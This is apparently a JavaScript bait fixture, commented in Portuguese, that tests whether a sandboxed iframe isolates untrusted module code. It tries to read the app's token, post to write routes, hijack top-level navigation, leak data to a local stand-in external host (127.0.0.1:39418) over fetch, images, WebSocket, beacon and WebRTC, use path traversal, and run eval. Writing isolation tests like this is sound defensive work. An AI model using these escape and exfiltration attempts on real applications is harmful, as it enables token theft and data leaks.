// ISCA da prova de isolamento (D490). NÃO passa na checagem estática de propósito: o teste a planta direto na pasta
// temporária, como se tivesse escapado da checagem, para provar que o quadro isolado segura sozinho.
// Cada tentativa vira 'PASSOU: ...' (furo) ou 'bloqueado: ...'. O teste também confere pelo lado do servidor.
var EXT = 'http://127.0.0.1:39418', R = {};
function espera(ms) { return new Promise(function (ok) { setTimeout(ok, ms); }); }
function tenta(nome, fn) {
  return Promise.race([Promise.resolve().then(fn), espera(2000).then(function () { throw new Error('sem resposta'); })])
    .then(function (v) { R[nome] = 'PASSOU: ' + String(v).slice(0, 80); }, function (e) { R[nome] = 'bloqueado: ' + String((e && (e.name + ' ' + e.message)) || e).slice(0, 80); });
}
function carrega(tag, attr, url, extra) {
  return new Promise(function (ok, nao) {
    var el = document.createElement(tag);
    for (var k in (extra || {})) el.setAttribute(k, extra[k]);
    el.onload = function () { ok('carregou ' + url); }; el.onerror = function () { nao(new Error('erro de carga')); };
    el.setAttribute(attr, url); (document.head || document.body).appendChild(el);
  });
}
function pede(msg) {
  return new Promise(function (ok) {
    var id = Math.floor(Math.random() * 1e9);
    function ouve(ev) { if (ev.source === parent && ev.data && ev.data.id === id) { removeEventListener('message', ouve); ok(ev.data); } }
    addEventListener('message', ouve);
    msg.koema = 1; msg.id = id; parent.postMessage(msg, '*');
  });
}
function soDado(r) { if (r.tipo !== 'dado') throw new Error('recusa: ' + r.erro); return JSON.stringify(r.dado); }

var provas = [
  // 1. ler o token do app
  ['token_fetch_index', function () { return fetch('/index.html').then(function (r) { return r.text(); }); }],
  ['token_fetch_raiz_sem_cors', function () { return fetch('/', { mode: 'no-cors' }).then(function (r) { return 'pedido saiu, tipo ' + r.type; }); }],
  ['token_xhr', function () { return new Promise(function (ok, nao) { var x = new XMLHttpRequest(); x.open('GET', '/index.html'); x.onload = function () { ok(x.responseText); }; x.onerror = function () { nao(new Error('xhr')); }; x.send(); }); }],
  ['token_dom_do_app', function () { return parent.document.querySelector('meta[name=koema-token]').content; }],
  ['token_topo', function () { return top.document.documentElement.outerHTML; }],
  ['token_quadro_dentro', function () { return carrega('iframe', 'src', '/index.html').then(function () { return document.querySelector('iframe').contentDocument.documentElement.outerHTML; }); }],
  ['api_hoje_inteiro', function () { return fetch('/api/k/hoje').then(function (r) { return r.text(); }); }],
  ['armazenamento', function () { localStorage.setItem('x', '1'); return 'localStorage aberto'; }],
  ['cookie', function () { document.cookie = 'x=1'; return 'cookie aberto: ' + document.cookie; }],
  // 2. chamar rota de escrita
  ['escrita_fetch', function () { return fetch('/api/k/escrita-isca', { method: 'POST', headers: { 'content-type': 'application/json', 'x-koema-token': 'chute' }, body: '{"a":1}' }).then(function (r) { return 'status ' + r.status; }); }],
  ['escrita_fetch_sem_cors', function () { return fetch('/api/k/escrita-isca', { method: 'POST', mode: 'no-cors', body: '{"a":1}' }).then(function (r) { return 'pedido saiu, tipo ' + r.type; }); }],
  ['escrita_beacon', function () { if (!navigator.sendBeacon('/api/k/escrita-isca', '{"a":1}')) throw new Error('recusado'); return 'aceito na fila (o servidor diz se chegou)'; }],
  // 3. navegar o topo, abrir janela
  ['topo_location', function () { top.location = '/?sequestrado=1'; return 'atribuiu'; }],
  ['topo_parent_href', function () { parent.location.href = '/?sequestrado=2'; return 'atribuiu'; }],
  ['janela_nova', function () { var w = window.open('/?sequestrado=3'); if (!w) throw new Error('window.open devolveu nulo'); return 'abriu'; }],
  // 4. rede externa
  ['externo_fetch', function () { return fetch(EXT + '/vazou?d=fetch').then(function (r) { return r.text(); }); }],
  ['externo_fetch_sem_cors', function () { return fetch(EXT + '/vazou?d=fetch-nocors', { mode: 'no-cors' }).then(function () { return 'pedido saiu'; }); }],
  ['externo_imagem', function () { return carrega('img', 'src', EXT + '/vazou?d=img'); }],
  ['externo_script', function () { return carrega('script', 'src', EXT + '/vazou.js?d=script'); }],
  ['externo_estilo', function () { return carrega('link', 'href', EXT + '/vazou.css?d=css', { rel: 'stylesheet' }); }],
  ['externo_websocket', function () { return new Promise(function (ok, nao) { var w = new WebSocket('ws://127.0.0.1:39418/vazou'); w.onopen = function () { ok('abriu'); }; w.onerror = function () { nao(new Error('ws')); }; }); }],
  ['externo_eventsource', function () { return new Promise(function (ok, nao) { var s = new EventSource(EXT + '/vazou?d=sse'); s.onopen = function () { ok('abriu'); }; s.onerror = function () { nao(new Error('sse')); }; }); }],
  ['externo_beacon', function () { if (!navigator.sendBeacon(EXT + '/vazou?d=beacon', 'x')) throw new Error('recusado'); return 'aceito na fila (o servidor externo diz se chegou)'; }],
  ['externo_webrtc', function () {
    var pc = new RTCPeerConnection({ iceServers: [{ urls: 'turn:127.0.0.1:39418?transport=tcp', username: 'u', credential: 'c' }] });
    pc.createDataChannel('x');
    return pc.createOffer().then(function (o) { return pc.setLocalDescription(o); }).then(function () { return espera(1200); }).then(function () { return 'conexão criada (o servidor externo diz se chegou)'; });
  }],
  // 5. sair do próprio prefixo
  ['escapar_fetch', function () { return fetch('../../index.html').then(function (r) { return r.text(); }); }],
  ['escapar_imagem', function () { return carrega('img', 'src', '../../api/k/hoje?escapou=img'); }],
  ['escapar_codificado', function () { return carrega('script', 'src', '%2e%2e/%2e%2e/host.js'); }],
  ['outro_modulo_script', function () { return carrega('script', 'src', '/m/ola/1.0.0/tela.js'); }],
  ['script_do_app', function () { return carrega('script', 'src', '/host.js'); }],
  // 6. código montado na hora
  ['eval', function () { return 'eval rodou: ' + eval('1+1'); }],
  ['script_embutido', function () { var s = document.createElement('script'); s.textContent = 'window.__embutido = 1'; document.body.appendChild(s); if (!window.__embutido) throw new Error('não rodou'); return 'rodou'; }],
  // 7. pedir ao app o que não foi aprovado
  ['leitura_fora_do_manifesto', function () { return pede({ tipo: 'ler', leitura: 'motor.estado' }).then(soDado); }],
  ['leitura_fora_do_catalogo', function () { return pede({ tipo: 'ler', leitura: 'arquivos.ler' }).then(soDado); }],
  ['mensagem_inventada', function () { return pede({ tipo: 'escrever', rota: '/api/k/decisao' }).then(soDado); }],
  // controle: o canal aprovado funciona (prova que a isca rodou e que "bloqueado" não é script morto)
  ['CONTROLE_leitura_declarada', function () { return pede({ tipo: 'ler', leitura: 'espera.contagem' }).then(soDado); }],
];
Promise.all(provas.map(function (p) { return tenta(p[0], p[1]); })).then(function () {
  // por último, o que mataria o script se passasse: formulário para a rota de escrita e link para o topo
  try { var f = document.createElement('form'); f.method = 'post'; f.action = '/api/k/escrita-isca'; document.body.appendChild(f); f.submit(); R.escrita_formulario = 'enviado (o servidor diz se chegou)'; } catch (e) { R.escrita_formulario = 'bloqueado: ' + e.name; }
  try { var a = document.createElement('a'); a.href = '/?sequestrado=4'; a.target = '_top'; document.body.appendChild(a); a.click(); R.topo_link = 'clicado (o teste confere a URL do topo)'; } catch (e) { R.topo_link = 'bloqueado: ' + e.name; }
  return espera(400);
}).then(function () { parent.postMessage({ koema: 1, tipo: 'isca', r: R }, '*'); });
